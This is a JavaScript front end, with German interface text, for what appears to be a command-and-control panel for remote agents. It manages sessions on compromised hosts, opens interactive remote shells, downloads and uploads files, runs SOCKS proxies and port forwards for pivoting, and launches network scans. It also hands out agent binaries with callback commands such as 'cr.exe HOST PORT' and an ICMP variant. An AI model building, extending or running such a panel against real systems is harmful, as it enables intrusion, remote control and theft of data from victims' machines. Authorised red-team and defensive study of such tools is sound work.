"use strict";

const $ = (id) => document.getElementById(id);
const state = { sessions: [], sel: null, pty: null, ws: null, cfg: {} };

function b64enc(str) {
  const bytes = new TextEncoder().encode(str);
  let bin = "";
  bytes.forEach((b) => (bin += String.fromCharCode(b)));
  return btoa(bin);
}

function b64dec(str) {
  const bin = atob(str);
  const bytes = Uint8Array.from(bin, (c) => c.charCodeAt(0));
  return new TextDecoder().decode(bytes);
}

function log(line, cls) {
  const el = $("log");
  const t = new Date().toLocaleTimeString();
  el.textContent += `[${t}] ${line}\n`;
  el.scrollTop = el.scrollHeight;
}

async function api(path, opts = {}) {
  const r = await fetch(path, { credentials: "same-origin", ...opts });
  if (!r.ok) throw new Error((await r.text()) || r.statusText);
  return r.headers.get("content-type")?.includes("json") ? r.json() : r.text();
}

/* ---------- WebSocket ---------- */
function connect() {
  const proto = location.protocol === "https:" ? "wss" : "ws";
  const ws = new WebSocket(`${proto}://${location.host}/ws`);
  state.ws = ws;
  ws.onopen = () => {
    $("link").classList.add("on");
    log("WebSocket verbunden");
    loadSessions();
  };
  ws.onclose = () => {
    $("link").classList.remove("on");
    log("WebSocket getrennt, neuer Versuch in 2 s");
    setTimeout(connect, 2000);
  };
  ws.onmessage = (ev) => {
    let m;
    try { m = JSON.parse(ev.data); } catch { return; }
    onEvent(m);
  };
}

function onEvent(m) {
  switch (m.t) {
    case "session":
      if (m.gone) {
        log(`Session ${m.gone} weg`);
        if (state.sel === m.gone) clearSel();
        loadSessions();
        return;
      }
      log(`Session ${m.session.id} (${m.session.addr}) online`);
      loadSessions();
      return;
    case "out":
      if (m.sid === state.sel) termWrite(m.d);
      return;
    case "stream":
      if (m.sid === state.sel && m.ssid === state.pty) {
        if (m.d) termWrite(b64dec(m.d));
        if (m.state === "closed") state.pty = null;
      }
      return;
      log(m.msg, "warn");
      return;
    case "xfer":
      $("file-log").textContent += `${m.state}: ${m.name} (${m.size} B)\n`;
      log(`Transfer ${m.state}: ${m.name}`);
      return;
    case "xfer_in":
      $("file-log").textContent += `Upload beim Agenten: ${m.msg}\n`;
      return;
    case "scan":
      addScan(m.host, m.port, m.open);
      return;
    case "scan_start":
      $("scan-list").innerHTML = "";
      log(`Scan startet (${m.total} Probes)`);
      return;
    case "scan_done":
      log("Scan fertig");
      return;
    case "pivot":
      log(`Pivot ${m.kind}: ${m.target}`);
      return;
    case "stream":
      return;
    default:
      log(JSON.stringify(m));
  }
}

/* ---------- Sessions ---------- */
async function loadSessions() {
  try {
    state.sessions = await api("/api/sessions");
  } catch (e) {
    state.sessions = [];
  }
  const box = $("sessions");
  box.innerHTML = "";
  for (const s of state.sessions) {
    const d = document.createElement("div");
    d.className = "session" + (s.id === state.sel ? " sel" : "");
    const meta = [s.meta.host, s.meta.user, s.meta.os, s.meta.arch].filter(Boolean).join(" · ");
    d.innerHTML = `<div class="h">${s.id}</div><div class="m">${s.addr}${meta ? " · " + meta : ""}</div>`;
    d.onclick = () => select(s.id);
    box.appendChild(d);
  }
  $("kill").disabled = !state.sel;
}

async function select(sid) {
  state.sel = sid;
  state.pty = null;
  termReset();
  await loadSessions();
  try {
    const r = await api("/api/pty", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid }),
    });
    state.pty = r.ssid;
    log(`PTY ${r.ssid} auf ${sid}`);
    if (state.ws && state.ws.readyState === 1) {
      state.ws.send(JSON.stringify({ t: "ready", sid }));
    }
    $("term").focus();
  } catch (e) {
    log(`PTY-Fehler: ${e.message}`, "err");
  }
}

function clearSel() {
  state.sel = null;
  state.pty = null;
  termReset();
  loadSessions();
}

/* ---------- Terminal ---------- */
const screen = { lines: [""], row: 0, col: 0, max: 4000 };
const tEl = () => $("term");

function termReset() {
  screen.lines = [""];
  screen.row = 0;
  screen.col = 0;
  paint();
}

function putChar(ch) {
  if (!screen.lines[screen.row]) screen.lines[screen.row] = "";
  let line = screen.lines[screen.row];
  if (line.length < screen.col) line += " ".repeat(screen.col - line.length);
  screen.lines[screen.row] = line.slice(0, screen.col) + ch + line.slice(screen.col + 1);
  screen.col += 1;
}

function termWrite(text) {
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === "\x1b") {
      const n = text[i + 1];
      if (n === "[") {
        i += 2;
        while (i < text.length && !/[@-~]/.test(text[i])) i++;
      } else if (n === "]") {
        i += 2;
        while (i < text.length && text[i] !== "\x07" &&
               !(text[i] === "\x1b" && text[i + 1] === "\\")) i++;
        if (text[i] === "\x1b") i++;
      } else i++;
      continue;
    }
    if (ch === "\r") { screen.col = 0; continue; }
    if (ch === "\n") {
      screen.row++;
      screen.col = 0;
      if (!screen.lines[screen.row]) screen.lines[screen.row] = "";
      continue;
    }
    if (ch === "\b") { screen.col = Math.max(0, screen.col - 1); continue; }
    if (ch === "\t") { screen.col += 8 - (screen.col % 8); continue; }
    if (ch === "\x07") continue;
    putChar(ch);
  }
  if (screen.lines.length > screen.max) {
    const cut = screen.lines.length - screen.max;
    screen.lines.splice(0, cut);
    screen.row = Math.max(0, screen.row - cut);
  }
  paint();
}

function paint() {
  const el = tEl();
  el.textContent = screen.lines.join("\n");
  el.scrollTop = el.scrollHeight;
}

const KEYMAP = {
  Enter: "\r", Backspace: "\x7f", Tab: "\t", Escape: "\x1b",
  ArrowUp: "\x1b[A", ArrowDown: "\x1b[B", ArrowRight: "\x1b[C", ArrowLeft: "\x1b[D",
  Home: "\x1b[H", End: "\x1b[F", Delete: "\x1b[3~", Insert: "\x1b[2~",
  PageUp: "\x1b[5~", PageDown: "\x1b[6~",
};

function termSend(data) {
  if (!state.ws || state.ws.readyState !== 1 || !state.sel) return;
  state.ws.send(JSON.stringify({ t: "in", sid: state.sel, d: b64enc(data) }));
}

$("term").addEventListener("keydown", (ev) => {
  if (ev.altKey || ev.metaKey) return;
  let out = null;
  if (ev.ctrlKey && ev.key.length === 1) {
    const c = ev.key.toLowerCase();
    if (c >= "a" && c <= "z") out = String.fromCharCode(c.charCodeAt(0) - 96);
    else if (ev.key === "[") out = "\x1b";
    else if (ev.key === "\\") out = "\x1c";
    else if (ev.key === "]") out = "\x1d";
  } else if (KEYMAP[ev.key]) {
    out = KEYMAP[ev.key];
  } else if (ev.key.length === 1) {
    out = ev.key;
  }
  if (out !== null) {
    ev.preventDefault();
    termSend(out);
  }
});

$("term").addEventListener("paste", (ev) => {
  ev.preventDefault();
  termSend(ev.clipboardData.getData("text"));
});


/* ---------- Aktionen ---------- */
$("refresh").onclick = loadSessions;

$("kill").onclick = async () => {
  if (!state.sel) return;
  await api(`/api/kill?sid=${state.sel}`, { method: "POST" });
  clearSel();
};

$("send").onclick = async () => {
  const line = $("verb").value.trim();
  if (!line || !state.sel) return;
  await api("/api/verb", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ sid: state.sel, line }),
  });
  $("verb").value = "";
};

$("verb").addEventListener("keydown", (ev) => {
  if (ev.key === "Enter") $("send").click();
});

$("ptyopen").onclick = () => state.sel && select(state.sel);

$("ptyclose").onclick = () => {
  if (!state.ws || !state.sel) return;
  state.ws.send(JSON.stringify({ t: "close", sid: state.sel }));
  state.pty = null;
};

$("dl-btn").onclick = () => {
  const p = $("dl-path").value.trim();
  if (!p || !state.sel) return;
  window.open(`/api/download?sid=${state.sel}&path=${encodeURIComponent(p)}`, "_blank");
};

$("up-btn").onclick = async () => {
  const path = $("up-path").value.trim();
  const file = $("up-file").files[0];
  if (!path || !file || !state.sel) return;
  const fd = new FormData();
  fd.append("name", path);
  fd.append("file", file);
  try {
    await api(`/api/upload?sid=${state.sel}`, { method: "POST", body: fd });
    $("file-log").textContent += `gesendet: ${path} (${file.size} B)\n`;
  } catch (e) {
    $("file-log").textContent += `Fehler: ${e.message}\n`;
  }
};

$("socks-btn").onclick = async () => {
  if (!state.sel) return;
  try {
    const r = await api("/api/socks", {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid: state.sel,
                             port: parseInt($("socks-port").value, 10) || 1080 }),
    });
    $("socks-state").textContent = r.running ? `läuft auf 127.0.0.1:${r.port}` : "aus";
    $("socks-btn").textContent = r.running ? "stoppen" : "starten";
  } catch (e) {
    log(`SOCKS: ${e.message}`, "err");
  }
};

async function loadForwards() {
  const rows = await api("/api/forward");
  $("fwd-list").innerHTML = "";
  for (const f of rows) {
    const tr = document.createElement("tr");
    tr.innerHTML = `<td>${f.name}</td><td>127.0.0.1:${f.bind}</td><td>${f.target}</td>`;
    const td = document.createElement("td");
    const btn = document.createElement("button");
    btn.textContent = "löschen";
    btn.className = "danger";
    btn.onclick = async () => {
      await api(`/api/forward?name=${f.name}`, { method: "DELETE" });
      loadForwards();
    };
    td.appendChild(btn);
    tr.appendChild(td);
    $("fwd-list").append(tr);
  }
}

$("fwd-btn").onclick = async () => {
  if (!state.sel || !$("fwd-target").value.trim()) return;
  await api("/api/forward", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ sid: state.sel,
                           bind: parseInt($("fwd-bind").value, 10) || 0,
                           target: $("fwd-target").value.trim() }),
  });
  loadForwards();
};

$("scan-btn").onclick = async () => {
  if (!state.sel) return;
  await api("/api/scan", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ sid: state.sel, hosts: $("scan-hosts").value,
                           ports: $("scan-ports").value }),
  });
};

function addScan(host, port, open) {
  const tr = document.createElement("tr");
  tr.innerHTML = `<td>${host}</td><td>${port}</td>
    <td class="${open ? "ok" : "bad"}">${open ? "offen" : "zu"}</td>`;
  $("scan-list").appendChild(tr);
}

/* ---------- Tabs & Agent ---------- */
document.querySelectorAll("nav button").forEach((b) => {
  b.onclick = () => {
    document.querySelectorAll("nav button").forEach((x) => x.classList.remove("act"));
    document.querySelectorAll(".tab").forEach((x) => x.classList.remove("act"));
    b.classList.add("act");
    $("tab-" + b.dataset.tab).classList.add("act");
    if (b.dataset.tab === "pivot") loadForwards();
  };
});

async function loadAgent() {
  try {
    state.cfg = await api("/api/config");
  } catch {
    return;
  }
  const host = location.hostname;
  $("agent-host").textContent = `${host}:${state.cfg.agent_port} (${state.cfg.transport})`;
  $("agent-dl").innerHTML = "";
  for (const name of state.cfg.files) {
    const a = document.createElement("a");
    a.href = `/agent/${name}`;
    a.textContent = name;
    a.style.cssText = "padding:6px 10px;border:1px solid var(--acc);border-radius:6px;color:var(--acc)";
    $("agent-dl").appendChild(a);
  }
  $("agent-cmd").textContent = state.cfg.transport === "icmp"
    ? `cr.exe -i ${host}\n./crl -i ${host}`
    : `cr.exe ${host} ${state.cfg.agent_port}\n./crl ${host} ${state.cfg.agent_port}`;
}

/* ---------- Init ---------- */
setInterval(() => { $("clock").textContent = new Date().toLocaleTimeString(); }, 1000);
connect();
loadSessions();
loadAgent();
log("UI bereit");

